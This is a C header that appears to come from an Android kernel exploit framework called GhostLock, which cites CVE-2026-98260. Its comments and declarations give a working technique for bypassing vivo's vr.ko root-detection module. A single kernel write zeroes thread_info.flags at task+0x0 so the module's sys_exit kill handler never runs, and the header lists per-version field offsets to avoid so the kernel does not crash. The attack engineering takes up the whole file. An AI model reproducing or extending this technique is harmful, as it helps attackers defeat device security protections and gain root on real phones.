/* GhostLock — the vivo vr.ko per-task tag clear, one shared policy.
 *
 * Two code paths must untag the victim task before it changes credentials:
 * the GhostLock backend (C++, stage W2b) and the timer tool (CVE-2026-98260,
 * standalone C). The module's cred hook evaluates a credential only when tag
 * A is already 0, so an already-tagged task keeps both tags, and its next
 * syscall return with euid or fsuid 0 is killed by the sys_exit rule. Only
 * the exploit's own write can clear the tags; the policy and the target
 * address live here once, and each caller supplies its own 8-byte zero-write
 * vehicle (the route's attack_write, or the timer's plant).
 *
 * The clear is ONE 8-byte zero write at task+0x0 (thread_info.flags):
 *   task+0x00  thread_info.flags   tag A at +0x4 (6.1) or +0x6 (6.6/6.12)
 *                                  and the TIF_SYSCALL_TRACEPOINT bit
 *   task+0x2c  tag B (padding)     deliberately left as 1; never write it or
 *                                  its aligned +0x28 window (see below)
 *
 * The flags word disables the module's only kill gate: vr.ko registers its
 * kill handler on the sys_exit tracepoint, which arm64 syscall_trace_exit()
 * calls only while TIF_SYSCALL_TRACEPOINT is set. Clearing the whole word
 * removes that bit (and tag A), so the surviving tag B = 1 is never
 * evaluated. The module's cred hook keys on tag A and clears both tags on
 * the untagged system/root path.
 *
 * The old second write at (task+0x2c)&~7 = task+0x28 was removed: that word
 * is thread_info.cpu on 6.x and thread_info.scs_sp on 5.10
 * (CONFIG_SHADOW_CALL_STACK=y), so zeroing it clobbers a live field (6.12
 * cpu hangs, 5.10 scs_sp panics). Writing at +0x2c itself would reach
 * __state at +0x30 — never do that either.
 *
 * No 5.x direction: auto clears only when a vr module is loaded AND the
 * profile's kernel major is >= 6 (the 5.10 modules have no tag core).
 *
 * There is no read-back: the write vehicle cannot verify a zero landed. A
 * caller that sees a failure must not release the task into a syscall
 * return (the task would still be tagged). */

#ifndef GHOSTLOCK_VRKO_TAG_H
#define GHOSTLOCK_VRKO_TAG_H

#include <stdio.h>

#ifdef __cplusplus
extern "C" {
#endif

/* The numeric values match config::VrKoMode; runtime_config.h asserts it. */
enum {
    VRKO_MODE_AUTO = 0,
    VRKO_MODE_ON = 1,
    VRKO_MODE_OFF = 2
};

struct vrko_probe {
    int readable;  /* /proc/modules was opened */
    int present;   /* a vr module is loaded (unreadable => assumed loaded) */
    char name[64]; /* the module's /proc/modules name, path-safe bytes only */
};

struct vrko_decision {
    int clear;         /* effective */
    int recommended;   /* present && major >= 6 */
    int major;
    const char *reason; /* "auto-no-module" | "auto-kernel-major" |
                           "auto-recommended" | "user-on" | "user-off" */
};

struct vrko_targets {
    unsigned long long flags_word; /* task + 0x0 */
};

enum {
    VRKO_CLEAR_OK = 0,
    VRKO_CLEAR_FLAGS_FAILED = 1
};

/* Lenient tri-state: on/1/true and off/0/false are explicit; anything else
 * (including NULL) is Auto. */
int vrko_mode_parse(const char *s);
const char *vrko_mode_name(int mode);

/* "6.6.127-android15-…" -> 6; a non-numeric prefix (or NULL) -> 0. */
int vrko_major_from_release(const char *release);

/* Scan an open /proc/modules stream for the first vr* module. The caller
 * owns `present` (scan only raises it) and `readable`. */
void vrko_scan_modules(FILE *f, struct vrko_probe *p);

/* Open /proc/modules; an open failure means readable=0 and present=1. */
void vrko_probe_modules(struct vrko_probe *p);

/* User choice against the recommendation. On/Off are final. */
struct vrko_decision vrko_decide(int mode, int major, const struct vrko_probe *p);

/* The single 8-byte zero-write target for a task. */
void vrko_plan(unsigned long long task, struct vrko_targets *t);

/* Write flags_word (tag A + the syscall-tracepoint bit); tag B is deliberately
 * left untouched. write_zero returns 0 on success, non-zero on failure. `what`
 * is a caller-facing label ("VR: flags+tagA"). */
int vrko_clear(const struct vrko_targets *t,
               int (*write_zero)(void *ctx, unsigned long long addr, const char *what),
               void *ctx);

#ifdef __cplusplus
}
#endif

#endif
